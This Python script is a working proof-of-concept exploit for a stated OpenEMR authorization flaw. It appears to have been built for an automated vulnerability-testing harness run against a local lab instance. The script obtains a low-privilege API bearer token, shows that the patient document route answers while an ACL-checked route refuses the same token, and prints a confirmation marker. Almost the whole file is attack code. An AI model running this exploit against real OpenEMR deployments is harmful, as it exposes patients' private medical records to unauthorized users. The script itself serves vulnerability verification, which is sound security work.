#!/usr/bin/env python3
"""
CVE-2026-25164 - OpenEMR < 8.0.0 REST route table missing authorization on document/insurance
routes (read/confirm only, differential)

apis/routes/_rest_routes_standard.inc.php does NOT call RestConfig::request_authorization_check()
for the document and insurance routes (other patient routes do). Any valid API bearer can reach
every patient's document/insurance data regardless of the token's OpenEMR ACLs (CWE-862).

Differential confirm: mint an authorization_code bearer as the LOW-PRIV user, then
  (a) GET /api/patient/1/document  -> reaches the controller (not a 401/403 authz denial), and
  (b) GET /api/user (admin/users ACL) -> 403 for the same token,
proving the ACL layer is active for this token but the document route skips it.
(The insurance half of the same finding is demonstrated by CVE-2026-33915.)

Routed to 8081 (7.0.4.0, < 8.0.0). Playwright venv.

Correction notes (from the logged runs and harness source; this rewrite has not been executed):
  - M1 ran this PoC with "--target 127.0.0.1" (no scheme/port), so client registration crashed.
    run_poc.py only passes the full base URL when the PoC exposes --site and --probe-file/--file.
  - M1 passes --user admin (config identity=admin). Admin legitimately passes the /api/user ACL,
    so the differential can only hold for a low-privilege account.
  - With no confirm_pattern configured, M1 requires the literal marker "[+] CONFIRMED".
  - The harness launches this file with an interpreter that lacks playwright. The PoC now re-execs
    itself under an interpreter that has it: AMENDER_PYTHON if set, else the lab venv path that
    the existing Metasploit modules use as their PYTHON default.
"""
import importlib.util
import os
import subprocess
import sys

PLAYWRIGHT_PYTHONS = [
    os.environ.get("AMENDER_PYTHON", ""),
    "/home/rezwan/openemr-lab/.amender-bvenv/bin/python",
]


def ensure_playwright():
    """Re-exec under an interpreter that can import playwright and requests, if this one cannot."""
    if importlib.util.find_spec("playwright") and importlib.util.find_spec("requests"):
        return
    for py in PLAYWRIGHT_PYTHONS:
        if not py or not os.access(py, os.X_OK):
            continue
        try:
            probe = subprocess.run([py, "-c", "import playwright.sync_api, requests"],
                                   capture_output=True, timeout=30)
        except (OSError, subprocess.TimeoutExpired):
            continue
        if probe.returncode == 0:
            print(f"[*] re-running under playwright interpreter: {py}", flush=True)
            os.execv(py, [py, os.path.abspath(__file__)] + sys.argv[1:])
    print("[-] environment error: no interpreter with playwright and requests found "
          f"(current: {sys.executable}). Install playwright there or set AMENDER_PYTHON.")
    sys.exit(3)


if __name__ == "__main__":
    ensure_playwright()

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "src"))
import requests
requests.packages.urllib3.disable_warnings()
from oauth_login import get_bearer

SCOPE = ("openid offline_access api:oemr user/document.read user/document.write "
         "user/patient.read user/user.read")
LOWPRIV_USER = os.environ.get("AMENDER_LOWPRIV_USER", "lowpriv")


def main():
    import argparse
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", default="http://localhost:8081")
    ap.add_argument("--user", default="lowpriv")
    ap.add_argument("--password", default=os.environ.get("AMENDER_PASSWORD", "pass"))
    # Canonical harness flags: their presence makes run_poc.py pass the full target URL.
    ap.add_argument("--site", default="default")
    ap.add_argument("--probe-file", default="", help="accepted for the harness; unused")
    a, _ = ap.parse_known_args()
    a.target = a.target.rstrip("/")
    api = a.target + "/apis/" + a.site + "/api"

    user = a.user
    if user == "admin":
        # An admin token proves nothing here; Stage 0 gives lowpriv the same lab password.
        user = LOWPRIV_USER
        print(f"[*] admin holds every ACL; using low-priv identity '{user}' for the differential")

    r = get_bearer(a.target, user, a.password, scope=SCOPE)
    if not r["ok"]:
        print("[-] bearer failed:", r); return 3
    h = {"Authorization": "Bearer " + r["access_token"]}
    doc = requests.get(api + "/patient/1/document", headers=h,
                       params={"path": ""}, verify=False, timeout=30)
    usr = requests.get(api + "/user", headers=h, verify=False, timeout=30)
    doc_reached = doc.status_code not in (401, 403)
    usr_denied = usr.status_code in (401, 403)
    print(f"[proof] low-priv bearer: GET /api/patient/1/document -> {doc.status_code} "
          f"(reached_controller={doc_reached}); GET /api/user -> {usr.status_code} (acl_denied={usr_denied})")
    print("        document body:", doc.text[:120])
    if doc_reached and usr_denied:
        print("[+] CONFIRMED CVE-2026-25164 - document route processed a non-authorized user "
              "(no request_authorization_check) while the ACL-checked /api/user denied the same "
              "token. Missing function-level authorization (CWE-862).")
        return 0
    print("[-] not confirmed"); return 2


if __name__ == "__main__":
    sys.exit(main())
